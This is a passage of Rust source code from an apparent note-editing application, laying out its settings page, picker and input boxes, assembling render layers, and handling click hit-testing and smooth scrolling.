        let frame = self.layout_box(
            fonts,
            "Settings".to_owned(),
            Some((&page.query, page.query.len())),
            room / box_row,
            pad,
        );
        let area = [
            frame.left + frame.inner * 0.5,
            frame.content_top,
            frame.left + frame.width - frame.inner * 0.5,
            frame.content_top + room,
        ];
        let (left, right) = (frame.text_left, frame.left + frame.width - frame.inner);
        let clip = meet(frame.clip, area);

        // Show the vault of these settings at the end of the title line.
        let vault = page.vault.clone();
        let wide = vault.chars().count() as f32 * cell;
        let spans = [(0..vault.len(), self.theme.dim)];
        self.page_text(
            fonts,
            vault,
            &spans,
            (Metrics::new(font_px, frame.row), false),
            ((right - wide).round(), top + frame.inner),
            frame.clip,
        );

        if let Some(at) = rows.get(page.selected) {
            let first = heads
                .iter()
                .any(|head_at| (head_at + head - at).abs() < 0.5);
            let above = if first { at - head } else { *at };
            if above < self.page_scroll {
                self.page_scroll = above;
            }
            if at + row - self.page_scroll > room {
                self.page_scroll = at + row - room;
            }
        }
        self.page_scroll = self.page_scroll.clamp(0.0, (tall - room).max(0.0));
        let origin = (area[1] - self.page_scroll).round();

        if page.is_empty() {
            let text = "There are no matches".to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            let down = ((row - line) / 2.0).round();
            self.page_text(
                fonts,
                text,
                &spans,
                (metrics, false),
                (left, origin + down),
                clip,
            );
        }

        let text_down = ((row - line) / 2.0).round();
        let mut index = 0;
        for (section, head_at) in page.sections.iter().zip(&heads) {
            let y = origin + head_at;
            let title = section.title.to_owned();
            let spans = [(0..title.len(), self.theme.dim)];
            self.page_text(
                fonts,
                title,
                &spans,
                (metrics, false),
                (left, y + head - line - (5.0 * scale).round()),
                clip,
            );
            if let Some(rule) = clipped_quad([left, y + head - border, right, y + head], area) {
                self.overlay_quads.push(Quad {
                    color: self.theme.panel_border,
                    ..rule
                });
            }
            for setting in &section.rows {
                let y = origin + rows[index];
                let rect = [area[0], y, area[2], y + row];
                let chosen = index == page.selected;
                if chosen && let Some(ground) = clipped_quad(rect, area) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            color: self.theme.panel_selected,
                            ..ground
                        },
                        (5.0 * scale).round(),
                    );
                }
                let reach = meet(rect, area);
                if reach[3] > reach[1] {
                    self.overlay_targets.push((reach, Target::Setting(index)));
                }
                let control_left = self.layout_control(
                    fonts,
                    &setting.control,
                    (index, chosen),
                    (right, y, row),
                    area,
                );
                // Show the setting name, and its description on the selected
                // row.
                let mut text = setting.name.to_owned();
                let mut spans = vec![(0..text.len(), self.theme.text)];
                if chosen && !setting.about.is_empty() {
                    let from = text.len();
                    text.push_str("   ");
                    text.push_str(setting.about);
                    spans.push((from..text.len(), self.theme.status_text));
                }
                let space = [clip[0], clip[1], control_left - cell, clip[3]];
                self.page_text(
                    fonts,
                    text,
                    &spans,
                    (metrics, false),
                    (left, y + text_down),
                    space,
                );
                index += 1;
            }
        }
    }

    /// Lays out the control of a settings row at its right end. Returns the
    /// left edge of the control.
    fn layout_control(
        &mut self,
        fonts: &mut FontSystem,
        control: &Control,
        (index, chosen): (usize, bool),
        (right, y, row): (f32, f32, f32),
        region: Rect,
    ) -> f32 {
        let scale = self.scale;
        let font_px = self.small_px();
        let line = self.small_line_px();
        let cell = ADVANCE_EM * font_px;
        let metrics = Metrics::new(font_px, line);
        let text_y = y + ((row - line) / 2.0).round();
        let inset = (4.0 * scale).round();
        let round = (5.0 * scale).round();
        // `part` draws a span of text with an optional clickable background.
        let part = |ui: &mut Ui,
                    fonts: &mut FontSystem,
                    text: String,
                    (x, ink): (f32, Rgba),
                    ground: Option<Rgba>,
                    target: Option<usize>| {
            let wide = text.chars().count() as f32 * cell;
            let place = meet([x, y + inset, x + wide, y + row - inset], region);
            if let (Some(color), Some(quad)) = (ground, clipped_quad(place, region)) {
                round_quad(
                    &mut ui.overlay_quads,
                    &mut ui.overlay_rounds,
                    Quad { color, ..quad },
                    round,
                );
            }
            let spans = [(0..text.len(), ink)];
            ui.page_text(fonts, text, &spans, (metrics, false), (x, text_y), place);
            if let Some(target) = target.filter(|_| place[3] > place[1]) {
                ui.overlay_targets
                    .push((place, Target::SettingPart(index, target)));
            }
        };
        // `hot` is true if the pointer is on a span that starts at `x`.
        let hot = |ui: &Ui, x: f32, chars: usize| {
            ui.pointed(&meet([x, y, x + chars as f32 * cell, y + row], region))
        };
        match control {
            Control::Switch(on) => {
                let (wide, tall) = ((34.0 * scale).round(), (18.0 * scale).round());
                let gap = (3.0 * scale).round();
                let knob = tall - 2.0 * gap;
                let x = right - wide;
                let top = y + ((row - tall) / 2.0).round();
                let (track, button) = match on {
                    true => (self.theme.accent, self.theme.panel),
                    false => (self.theme.panel_border, self.theme.status_text),
                };
                let at = match on {
                    true => x + wide - knob - gap,
                    false => x + gap,
                };
                let pieces = [
                    ([x, top, x + wide, top + tall], track, tall / 2.0),
                    (
                        [at, top + gap, at + knob, top + gap + knob],
                        button,
                        knob / 2.0,
                    ),
                ];
                // Skip a clipped piece, because part of a round shape is not
                // round.
                for (rect, color, radius) in pieces {
                    if meet(rect, region) == rect {
                        round_quad(
                            &mut self.overlay_quads,
                            &mut self.overlay_rounds,
                            Quad {
                                x: rect[0],
                                y: rect[1],
                                w: rect[2] - rect[0],
                                h: rect[3] - rect[1],
                                color,
                            },
                            radius,
                        );
                    }
                }
                x
            }
            Control::Choice {
                options,
                chosen: on,
            } => {
                // All options share one field, and the selected option is
                // marked.
                let chars: usize = options
                    .iter()
                    .map(|option| option.chars().count() + 2)
                    .sum();
                let start = right - chars as f32 * cell;
                let field = [start, y + inset, right, y + row - inset];
                if let Some(quad) = clipped_quad(field, region) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            color: self.theme.background,
                            ..quad
                        },
                        round,
                    );
                }
                let mut x = right;
                for (at, option) in options.iter().enumerate().rev() {
                    let text = format!(" {option} ");
                    let chars = text.chars().count();
                    x -= chars as f32 * cell;
                    let (ground, ink) = match (at == *on, hot(self, x, chars)) {
                        (true, _) => (Some(self.theme.accent), self.theme.background),
                        (false, true) => (Some(self.theme.panel_selected), self.theme.text),
                        (false, false) => (None, self.theme.status_text),
                    };
                    part(self, fonts, text, (x, ink), ground, Some(at));
                }
                start
            }
            Control::Value(_) | Control::Number(_) => {
                let (now, less, more) = match control {
                    Control::Number(number) => (number.to_string(), " \u{2212} ", " + "),
                    Control::Value(now) => (now.clone(), " \u{2039} ", " \u{203a} "),
                    _ => unreachable!("matched above"),
                };
                let ends = |ui: &Ui, x: f32| match hot(ui, x, 3) {
                    true => (ui.theme.accent, Some(ui.theme.background)),
                    false if chosen => (ui.theme.status_text, None),
                    false => (ui.theme.dim, None),
                };
                let mut x = right - 3.0 * cell;
                let (ink, ground) = ends(self, x);
                part(self, fonts, more.to_owned(), (x, ink), ground, Some(1));
                x -= now.chars().count() as f32 * cell;
                let ink = self.theme.text;
                part(self, fonts, now, (x, ink), None, None);
                x -= 3.0 * cell;
                let (ink, ground) = ends(self, x);
                part(self, fonts, less.to_owned(), (x, ink), ground, Some(0));
                x
            }
            Control::Go(now) => {
                // Truncate a long value at its start, because the end tells
                // places apart.
                let most = 36;
                let count = now.chars().count();
                let shown: String = match count > most {
                    true => {
                        let kept: String = now.chars().skip(count - most + 1).collect();
                        format!("\u{2026}{kept}")
                    }
                    false => now.clone(),
                };
                let text = format!("{shown} \u{203a} ");
                let x = right - text.chars().count() as f32 * cell;
                let ink = match chosen {
                    true => self.theme.status_text,
                    false => self.theme.dim,
                };
                part(self, fonts, text, (x, ink), None, None);
                x
            }
        }
    }

    fn box_width(&self, pad: f32) -> f32 {
        (760.0 * self.scale)
            .min(self.width - 2.0 * pad)
            .max((self.small_line_px() + 6.0 * self.scale).round() * 4.0)
    }

    pub fn picker_columns(&self) -> usize {
        let pad = (28.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        let cells = (self.box_width(pad) - 2.0 * inner) / (ADVANCE_EM * self.small_px());
        (cells.floor() as usize).saturating_sub(3)
    }

    /// Lays out the shared frame of pickers and input boxes: a bordered box
    /// with a title and an input line. Returns the box position and the start
    /// of the content below the input line.
    fn layout_box(
        &mut self,
        fonts: &mut FontSystem,
        title: String,
        typed: Option<(&str, usize)>,
        body_rows: f32,
        pad: f32,
    ) -> BoxFrame {
        let font_px = self.small_px();
        let row = (self.small_line_px() + 6.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        let border = self.scale.round().max(1.0);

        let width = self.box_width(pad);
        let left = ((self.width - width) / 2.0).round();
        let top = (self.tab_bar_height + pad * 1.4).round();
        let head = if typed.is_some() { 2.0 } else { 1.0 };
        let height = inner * 2.0
            + row * (head + body_rows)
            + if body_rows > 0.0 { inner * 0.5 } else { 0.0 };
        self.overlay_frame = Some([left, top, left + width, top + height]);

        let round = (8.0 * self.scale).round();
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left - border,
                y: top - border,
                w: width + 2.0 * border,
                h: height + 2.0 * border,
                color: self.theme.panel_border,
            },
            round + border,
        );
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left,
                y: top,
                w: width,
                h: height,
                color: self.theme.panel,
            },
            round,
        );

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, row);
        let text_left = left + inner;
        let clip = [text_left, top, left + width - inner, top + height];

        let spans = [(0..title.len(), self.theme.dim)];
        let mut heading = Buffer::new(fonts, metrics);
        set_lines(
            &mut heading,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(title, &attrs, &spans)],
        );
        self.overlay_text.push((
            heading,
            Placed {
                x: text_left,
                y: top + inner,
                clip,
            },
        ));

        let Some((typed, cursor)) = typed else {
            return BoxFrame {
                left,
                width,
                inner,
                row,
                text_left,
                clip,
                content_top: top + inner + row + inner * 0.5,
                metrics,
            };
        };
        // Draw the input line on a darker field, with a caret.
        let query_top = top + inner + row;
        round_quad(
            &mut self.overlay_quads,
            &mut self.overlay_rounds,
            Quad {
                x: left + inner * 0.5,
                y: query_top,
                w: width - inner,
                h: row,
                color: self.theme.background,
            },
            (5.0 * self.scale).round(),
        );
        let line = format!("> {typed}");
        let spans = [(0..line.len(), self.theme.text), (0..1, self.theme.accent)];
        let mut query = Buffer::new(fonts, metrics);
        set_lines(
            &mut query,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(line, &attrs, &spans)],
        );
        let typed_width = query.layout_runs().next().map_or(0.0, |run| run.line_w);
        // The caret is after the typed text unless the cursor moves back.
        let lead = "> ".len();
        let before = match cursor >= typed.len() {
            true => typed_width,
            false => span_extent(&query, 0..lead + cursor).map_or(0.0, |(x, w)| x + w),
        };
        // Scroll the input horizontally, with some context kept before the
        // caret.
        let caret = ADVANCE_EM * font_px;
        let room = clip[2] - text_left;
        let to_end = (typed_width + caret - room).max(0.0);
        let over = to_end.min((before - 2.0 * caret).max(0.0)).round();
        self.overlay_quads.push(Quad {
            x: text_left + before - over,
            y: query_top + row * 0.19,
            w: match cursor >= typed.len() {
                true => caret,
                false => (2.0 * self.scale).round(),
            },
            h: row * 0.62,
            color: self.theme.cursor,
        });
        self.typing_at = Some(Typing {
            x: text_left + before - over,
            y: query_top,
            tall: row,
            font_px,
        });
        self.overlay_text.push((
            query,
            Placed {
                x: text_left - over,
                y: query_top,
                clip,
            },
        ));

        BoxFrame {
            left,
            width,
            inner,
            row,
            text_left,
            clip,
            content_top: query_top + row + inner * 0.5,
            metrics,
        }
    }

    /// Lays out a picker: an input line and the matches below it. A click
    /// selects a row, and the selected row shows its action buttons.
    fn layout_picker(&mut self, fonts: &mut FontSystem, picker: &Picker, pad: f32) {
        // A confirmation has answers to choose, with no input line.
        let asked = picker.kind == PickerKind::Confirm;
        // The title count excludes the entries that create an item or go
        // elsewhere.
        let title = match picker.count() {
            Some(count) if count > 0 => format!("{}  ({count})", picker.heading()),
            _ => picker.heading(),
        };
        let hint = picker.hint();
        let extra = if hint.is_empty() { 0.0 } else { 1.2 };
        // Use as many rows as fit, up to `Picker::MAX_VISIBLE_ROWS`, with box
        // metrics computed as the box computes them.
        let box_row = (self.small_line_px() + 6.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        let head = if asked { 1.0 } else { 2.0 };
        let content_top = (self.tab_bar_height + pad * 1.4).round() + inner + box_row * head;
        let foot = self.height - self.bar_height() - inner * 2.0;
        let fits = ((foot - content_top) / box_row - extra).floor().max(1.0) as usize;
        let most = fits.min(Picker::MAX_VISIBLE_ROWS);
        let listed = picker.items.len().clamp(1, most);
        let typed = (!asked).then_some((picker.query.as_str(), picker.caret()));
        let frame = self.layout_box(fonts, title, typed, listed as f32 + extra, pad);
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let cell = ADVANCE_EM * self.small_px();
        let across = ((frame.clip[2] - frame.text_left) / cell).floor().max(4.0) as usize;

        // Scroll the matches only enough to keep the selection in view.
        let first = folio_app::first_visible_row(
            self.list_first,
            picker.selected,
            most,
            picker.items.len(),
        );
        self.list_first = first;
        let mut lines: Vec<BufferLine> = Vec::with_capacity(listed);
        if picker.items.is_empty() {
            let text = picker.empty_text().to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            lines.push(styled_line(text, &attrs, &spans));
        }
        for (at, item) in picker.items.iter().enumerate().skip(first).take(most) {
            let mark = match item.checked {
                Some(true) => "\u{2713} ",
                Some(false) => "  ",
                None => "",
            };
            // A row with a check state uses its mark as the icon.
            let picture = match item.checked {
                Some(_) => String::new(),
                None => iconed(item.icon()),
            };
            // Reserve space for action buttons on the selected row.
            let buttons: usize = match at == picker.selected {
                true => (item.buttons.iter())
                    .map(|button| button.label.chars().count() + 3)
                    .sum(),
                false => 0,
            };
            let taken = mark.chars().count() + picture.chars().count() + 1 + buttons;
            let cut = |text: &str, room: usize| -> String {
                match text.chars().count() > room {
                    true => {
                        let kept: String = text.chars().take(room.saturating_sub(1)).collect();
                        format!("{kept}\u{2026}")
                    }
                    false => text.to_owned(),
                }
            };
            let named = cut(&item.label, across.saturating_sub(taken).max(2));
            let left = across.saturating_sub(taken + named.chars().count() + 3);
            let detail = match left {
                0 => String::new(),
                left => cut(&item.detail, left),
            };
            let gap = if detail.is_empty() { "" } else { "   " };
            let lead = mark.len() + picture.len();
            let text = format!("{mark}{picture}{named}{gap}{detail}");
            let label = lead..lead + named.len();
            let mut spans = vec![
                (0..mark.len(), self.theme.accent),
                (mark.len()..lead, self.theme.dim),
                (label.clone(), self.theme.text),
                (label.end..text.len(), self.theme.dim),
            ];
            // Emphasise the matched characters that remain in a truncated name.
            let shown = named.chars().count() - usize::from(named != item.label);
            let matched = item.matched.iter().filter(|&&matched| matched < shown);
            spans.extend(matched.map(|&matched| {
                let start = label.start + char_to_byte(&named, matched);
                (
                    start..label.start + char_to_byte(&named, matched + 1),
                    self.theme.accent,
                )
            }));
            let kept = detail.chars().count() - usize::from(detail != item.detail);
            if !item.found.is_empty() && item.found.end <= kept {
                let from = label.end + gap.len();
                spans.push((
                    from + char_to_byte(&detail, item.found.start)
                        ..from + char_to_byte(&detail, item.found.end),
                    self.theme.text,
                ));
            }
            lines.push(styled_line(text, &attrs, &spans));

            let y = frame.content_top + (at - first) as f32 * frame.row;
            let rect = [
                frame.left + frame.inner * 0.5,
                y,
                frame.left + frame.width - frame.inner * 0.5,
                y + frame.row,
            ];
            if at == picker.selected {
                round_quad(
                    &mut self.overlay_quads,
                    &mut self.overlay_rounds,
                    Quad {
                        x: rect[0],
                        y,
                        w: rect[2] - rect[0],
                        h: frame.row,
                        color: self.theme.panel_selected,
                    },
                    (5.0 * self.scale).round(),
                );
            }
            self.overlay_targets.push((rect, Target::Row(at)));

            // Show the actions of the selected row as buttons at its right end.
            if at == picker.selected {
                let mut right = rect[2] - frame.inner * 0.5;
                for (index, button) in item.buttons.iter().enumerate().rev() {
                    let w = (button.label.chars().count() as f32 + 2.0) * cell;
                    let place = [
                        right - w,
                        y + 2.0 * self.scale,
                        right,
                        y + frame.row - 2.0 * self.scale,
                    ];
                    let color = if self.pointed(&place) {
                        self.theme.accent
                    } else {
                        self.theme.background
                    };
                    let ink = if self.pointed(&place) {
                        self.theme.background
                    } else {
                        self.theme.status_text
                    };
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            x: place[0],
                            y: place[1],
                            w,
                            h: place[3] - place[1],
                            color,
                        },
                        (4.0 * self.scale).round(),
                    );
                    let text = format!(" {} ", button.label);
                    let spans = [(0..text.len(), ink)];
                    let mut label = Buffer::new(fonts, frame.metrics);
                    set_lines(
                        &mut label,
                        fonts,
                        frame.metrics,
                        None,
                        Wrap::None,
                        vec![styled_line(text, &attrs, &spans)],
                    );
                    let at_y = frame.content_top + (at - first) as f32 * frame.row;
                    self.overlay_text.push((
                        label,
                        Placed {
                            x: place[0],
                            y: at_y,
                            clip: place,
                        },
                    ));
                    self.overlay_targets
                        .push((place, Target::RowButton(at, index)));
                    right -= w + cell * 0.5;
                }
            }
        }
        let mut list = Buffer::new(fonts, frame.metrics);
        set_lines(&mut list, fonts, frame.metrics, None, Wrap::None, lines);
        self.overlay_text.push((
            list,
            Placed {
                x: frame.text_left,
                y: frame.content_top,
                clip: frame.clip,
            },
        ));

        if !hint.is_empty() {
            let text = hint.to_owned();
            let spans = [(0..text.len(), self.theme.dim)];
            let mut help = Buffer::new(fonts, frame.metrics);
            set_lines(
                &mut help,
                fonts,
                frame.metrics,
                None,
                Wrap::None,
                vec![styled_line(text, &attrs, &spans)],
            );
            let y = frame.content_top + listed as f32 * frame.row + frame.row * 0.2;
            self.overlay_text.push((
                help,
                Placed {
                    x: frame.text_left,
                    y,
                    clip: frame.clip,
                },
            ));
        }
    }

    /// Lays out a single-line input box, such as quick capture.
    fn layout_input(&mut self, fonts: &mut FontSystem, input: &InputBox, pad: f32) {
        let typed = Some((input.text.as_str(), input.caret()));
        let hint = input.hint().to_owned();
        let rows = if hint.is_empty() { 0.0 } else { 1.0 };
        let frame = self.layout_box(fonts, input.title.clone(), typed, rows, pad);
        if hint.is_empty() {
            return;
        }
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let spans = [(0..hint.len(), self.theme.dim)];
        let mut help = Buffer::new(fonts, frame.metrics);
        set_lines(
            &mut help,
            fonts,
            frame.metrics,
            None,
            Wrap::None,
            vec![styled_line(hint, &attrs, &spans)],
        );
        self.overlay_text.push((
            help,
            Placed {
                x: frame.text_left,
                y: frame.content_top,
                clip: frame.clip,
            },
        ));
    }

    /// Returns the frame from the last call to [`Ui::layout`].
    pub fn scene(&self) -> Scene<'_> {
        let small_left = self.status_left_x;
        let foot = self.body_top + self.body_height;
        // The text of each pane is clipped to its own area.
        let text_of = |pane: &'_ Pane| -> (f32, [f32; 4]) {
            let top = (self.body_top - pane.lift).round();
            (top, [pane.left, self.tab_bar_height, pane.right, foot])
        };
        let (top, clip) = text_of(&self.pane);
        let mut base = vec![
            TextBlock {
                buffer: &self.pane.body,
                x: self.pane.body_left,
                y: top,
                clip,
                color: self.theme.text,
            },
            TextBlock {
                buffer: &self.status_left,
                x: small_left,
                y: self.status_text_y,
                clip: [
                    0.0,
                    self.status_text_y,
                    self.status_right_x - 8.0 * self.scale,
                    self.height,
                ],
                color: self.theme.status_text,
            },
            TextBlock {
                buffer: &self.status_right,
                x: self.status_right_x,
                y: self.status_text_y,
                clip: [0.0, self.status_text_y, self.width, self.height],
                color: self.theme.status_text,
            },
        ];
        if let Some((buffer, placed)) = &self.pane.cursor_glyph {
            base.push(TextBlock {
                buffer,
                x: placed.x,
                y: placed.y,
                clip: placed.clip,
                color: self.theme.text,
            });
        }
        if self.tab_bar_height > 0.0 {
            base.push(TextBlock {
                buffer: &self.tabs,
                x: self.tabs_x,
                y: ((self.tab_bar_height - self.small_line_px()) / 2.0).round(),
                clip: [0.0, 0.0, self.tabs_right, self.tab_bar_height],
                color: self.theme.dim,
            });
        }
        if self.side_width > 0.0 {
            let inner = (12.0 * self.scale).round();
            let right = self.side_width - 6.0 * self.scale;
            let bottom = self.status_text_y - 6.0 * self.scale;
            base.push(TextBlock {
                buffer: &self.side_tools,
                x: inner,
                y: (self.tab_bar_height + inner * 0.8).round(),
                clip: [0.0, self.tab_bar_height, right, self.side_list_top],
                color: self.theme.text,
            });
            base.push(TextBlock {
                buffer: &self.side,
                x: inner,
                y: self.side_list_top - self.side_scroll,
                clip: [0.0, self.side_list_top, right, bottom],
                color: self.theme.text,
            });
        }
        let placed = |texts| placed_text(texts, self.theme.text);
        if let Some(other) = &self.other {
            let (top, clip) = text_of(other);
            base.push(TextBlock {
                buffer: &other.body,
                x: other.body_left,
                y: top,
                clip,
                color: self.theme.text,
            });
        }
        // Place line numbers at the current text position, and hide them while
        // another item covers the note area.
        for pane in [Some(&self.pane), self.other.as_ref()]
            .into_iter()
            .flatten()
        {
            let (top, clip) = text_of(pane);
            let beside = [clip[0], clip[1], pane.body_left.min(clip[2]), clip[3]];
            base.extend(pane.gutter.iter().map(|(buffer, left_of, down)| TextBlock {
                buffer,
                x: pane.body_left - left_of,
                y: top + down,
                clip: beside,
                color: self.theme.dim,
            }));
        }
        base.extend(placed(&self.agent_text));
        if let Some(said) = self.agent_said.as_ref().filter(|_| self.agent_width > 0.0) {
            base.push(TextBlock {
                buffer: &said.buffer,
                x: said.placed.x,
                y: said.placed.y,
                clip: said.placed.clip,
                color: self.theme.text,
            });
        }
        base.extend(self.terminal_text());
        for pane in [Some(&self.pane), self.other.as_ref()]
            .into_iter()
            .flatten()
        {
            if let Some(Room {
                message: Some((buffer, placed)),
                ..
            }) = &pane.room
            {
                base.push(TextBlock {
                    buffer,
                    x: placed.x,
                    y: placed.y,
                    clip: placed.clip,
                    color: self.theme.warning,
                });
            }
        }
        Scene {
            background: self.theme.background,
            layers: vec![
                Layer {
                    quads: &self.quads,
                    rounds: &self.rounds,
                    images: &self.images,
                    texts: base,
                },
                Layer {
                    quads: &[],
                    rounds: &[],
                    images: &self.chrome_images,
                    texts: Vec::new(),
                },
                Layer {
                    quads: &self.float_quads,
                    rounds: &self.float_rounds,
                    images: &self.float_images,
                    texts: placed(&self.float_text),
                },
                Layer {
                    quads: &self.overlay_quads,
                    rounds: &self.overlay_rounds,
                    images: &self.overlay_images,
                    texts: placed(&self.overlay_text),
                },
                // Composition text is the top layer, because it is at the input
                // position in any item.
                Layer {
                    quads: &self.ime_quads,
                    rounds: &[],
                    images: &[],
                    texts: placed(&self.ime_text),
                },
            ],
        }
    }

    /// Returns the click target under a window point, if any.
    pub fn hit(&self, x: f32, y: f32, rope: &Rope) -> Option<Target> {
        let within = |rect: &Rect| x >= rect[0] && x < rect[2] && y >= rect[1] && y < rect[3];
        let topmost = |targets: &[(Rect, Target)]| {
            let found = targets.iter().rev().find(|(rect, _)| within(rect));
            found.map(|(_, target)| target.clone())
        };
        // Window buttons are above everything.
        if let Some(target) = topmost(&self.window_targets) {
            return Some(target);
        }
        // The title bar moves the window wherever nothing else is on it.
        let on_bar = self.title_bar.is_some_and(|bar| within(&bar));
        let bar = on_bar.then_some(Target::Window(Frame::Drag));
        // An open menu or list is above everything else.
        if let Some(frame) = &self.overlay_frame {
            let over = topmost(&self.overlay_targets).or(within(frame).then_some(Target::Inside));
            if over.is_some() {
                return over;
            }
            // A modal overlay receives all clicks, but the settings page leaves
            // the area around it clickable.
            if self.overlay_modal {
                return bar;
            }
        }
        if let Some(target) = topmost(&self.chrome_targets) {
            return Some(target);
        }
        if bar.is_some() || self.overlay_frame.is_some() {
            return bar;
        }
        if x < self.side_width {
            return None;
        }
        // A click on a Typst preview page goes to its source position.
        if let Some(place) = self.page_at(x, y) {
            return Some(place);
        }
        if y < self.body_top || y > self.body_top + self.body_height || self.over_preview(x) {
            return None;
        }
        // Run the hit test again after the focus change.
        if self.over_other(x) {
            return Some(Target::OtherPane);
        }
        if x < self.pane.left || x >= self.pane.right {
            return None;
        }
        let cursor = self
            .pane
            .body
            .hit(x - self.pane.body_left, y - self.text_top())?;
        // Map output and preview rows to their source line.
        let row = self.line_row(cursor.line)?;
        let cursor = if row == cursor.line {
            cursor
        } else {
            Cursor::new(row, 0)
        };
        let line = self.line_of(row)?.min(rope.len_lines() - 1);
        let (start, end) = (line_start(rope, line), line_end(rope, line));
        let shown = self.pane.lines.get(row)?;
        if shown
            .checkbox
            .as_ref()
            .is_some_and(|bytes| bytes.contains(&cursor.index) || bytes.end == cursor.index)
        {
            return Some(Target::Checkbox(start));
        }
        // Convert the display column to the source column.
        let display_column = shown
            .text
            .char_indices()
            .take_while(|(byte, _)| *byte < cursor.index)
            .count();
        Some(Target::Text(
            (start + shown.source_column(display_column)).min(end),
        ))
    }

    /// Returns the text position nearest a window point, for a drag selection.
    /// A point outside the text counts as on its nearest edge.
    pub fn hit_text(&self, x: f32, y: f32, rope: &Rope) -> Option<usize> {
        let left = self.pane.body_left;
        let x = between(x, left, left + self.pane.text_width);
        let top = self.body_top + 1.0;
        let y = between(y, top, self.body_top + self.body_height - 1.0);
        if let Some(cursor) = self
            .pane
            .body
            .hit(x - self.pane.body_left, y - self.text_top())
        {
            let row = self.line_row(cursor.line)?;
            let line = self.line_of(row)?.min(rope.len_lines() - 1);
            let shown = self.pane.lines.get(row)?;
            let column = match row == cursor.line {
                true => shown
                    .text
                    .char_indices()
                    .take_while(|(byte, _)| *byte < cursor.index)
                    .count(),
                false => usize::MAX,
            };
            let (start, end) = (line_start(rope, line), line_end(rope, line));
            return Some(
                start
                    .saturating_add(shown.source_column(column.min(shown.text.chars().count())))
                    .min(end),
            );
        }
        // Below the last line, return the end of the last shown line.
        let last = self.line_row(self.pane.lines.len().checked_sub(1)?)?;
        let last = self.line_of(last)?.min(rope.len_lines() - 1);
        Some(line_end(rope, last))
    }

    /// Scrolls by `delta` lines, as the wheel does, and moves the cursor if it
    /// leaves the screen. A smooth view reaches the position over the next
    /// frames, otherwise at once.
    #[cfg(test)]
    fn scroll_lines(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, delta: isize) {
        self.scroll_by(fonts, view, delta as f32);
    }

    /// Scrolls by `lines` lines of text, fractions included, and moves the
    /// cursor to keep it on screen. With smooth scroll, the view reaches the
    /// target over the next frames.
    pub fn scroll_by(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, lines: f32) {
        self.wheel_turned(fonts, view, lines, true);
    }

    /// Returns true if `x` is over the pane without focus, in a two-pane
    /// layout.
    pub fn over_other(&self, x: f32) -> bool {
        let over = |pane: &Pane| x >= pane.left && x < pane.right;
        self.other.as_ref().is_some_and(over)
    }

    /// Scrolls the pane without focus, as [`Ui::scroll_by`] scrolls the focused
    /// pane. The focus does not move.
    pub fn scroll_other(&mut self, fonts: &mut FontSystem, view: &mut View<'_>, lines: f32) {
        self.wheel_turned(fonts, view, lines, false);
    }

    fn wheel_turned(
        &mut self,
        fonts: &mut FontSystem,
        view: &mut View<'_>,
        lines: f32,
        keys: bool,
    ) {
        let (line_px, tall) = (self.line_px(), self.body_height);
        let glides = self.animated && view.smooth;
        let pane = match keys {
            true => &mut self.pane,
            false => match self.other.as_mut() {
                Some(other) => other,
                None => return,
            },
        };
        pane.wheel += lines * line_px;
        if glides {
            // Clamp the pending distance so the glide ends soon after the wheel
            // stops.
            let most = 3.0 * tall.max(line_px);
            pane.wheel = pane.wheel.clamp(-most, most);
            self.gliding = true;
        } else {
            self.layout(fonts, view);
        }
    }
}

/// The workspace state of a note and of the pane that shows it.
#[derive(Clone, Copy)]
struct Showing<'a> {
    path: &'a str,
    typst_math: bool,
    others: &'a [(usize, usize)],
    problems: &'a [Problem],
    outputs: (&'a [Output], u64),
    /// True if the pane has the keyboard focus.
    keys: bool,
    /// Line and column of text input in the note, from the focused pane, for a
    /// pane without focus.
    typing: Option<(usize, usize)>,
    /// Pane position: the left or only pane, or the right pane.
    side: usize,
}

/// Layout values shared by every pane of a frame.
#[derive(Clone, Copy)]
struct Shared<'a> {
    rendered: bool,
    smooth: bool,
    spelling: Option<&'a Speller>,
    completion: Option<&'a Completion>,
    /// True if a menu or a list is open over the note.
    covered: bool,
    /// True if the keyboard focus is in an agent or in the terminal, not in the
    /// note.
    elsewhere: bool,
    /// Time since the last frame, in seconds.
    moment: f32,
    /// Height at the bottom of the window outside the note: the status line and
    /// any terminal pane.
    below: f32,
}

/// Inputs to the layout of the note text, other than the text itself.
#[derive(Clone, Copy)]
struct Shown<'a> {
    /// Number of text lines that fit in the window height.
    rows: usize,
    path: &'a str,
    rendered: bool,
    outputs: (&'a [Output], u64),
}

/// Time for the view to cover most of the distance to its target, in seconds.
const GLIDE: f32 = 0.055;

/// Returns the step of this frame toward a target `left` pixels away, in whole
/// pixels and at least one pixel.
fn ease(left: f32, moment: f32) -> f32 {
    let step = (left * (1.0 - (-moment / GLIDE).exp())).round();
    match step.abs() < 1.0 {
        true => left.signum() * left.abs().min(1.0),
        false => step,
    }
}

fn between(place: f32, low: f32, high: f32) -> f32 {
    place.min(high).max(low)
}

/// Returns the line count, without the empty line after a final newline.
fn written_lines(rope: &Rope) -> usize {
    let (lines, chars) = (rope.len_lines(), rope.len_chars());
    let ends_broken = chars > 0 && rope.char(chars - 1) == '\n';
    if ends_broken { lines - 1 } else { lines }
}

/// Returns the blank row under the piece that the user edits.
fn room_line() -> markdown::Line {
    markdown::Line {
        text: " ".to_owned(),
        spans: Vec::new(),
        kind: LineKind::Collapsed,
        map: Some(vec![0]),
        code: Vec::new(),
        labels: Vec::new(),
        struck: Vec::new(),
        checkbox: None,
        embeds: Vec::new(),
    }
}

/// Returns a row of code output, shown under the code and not part of the note.
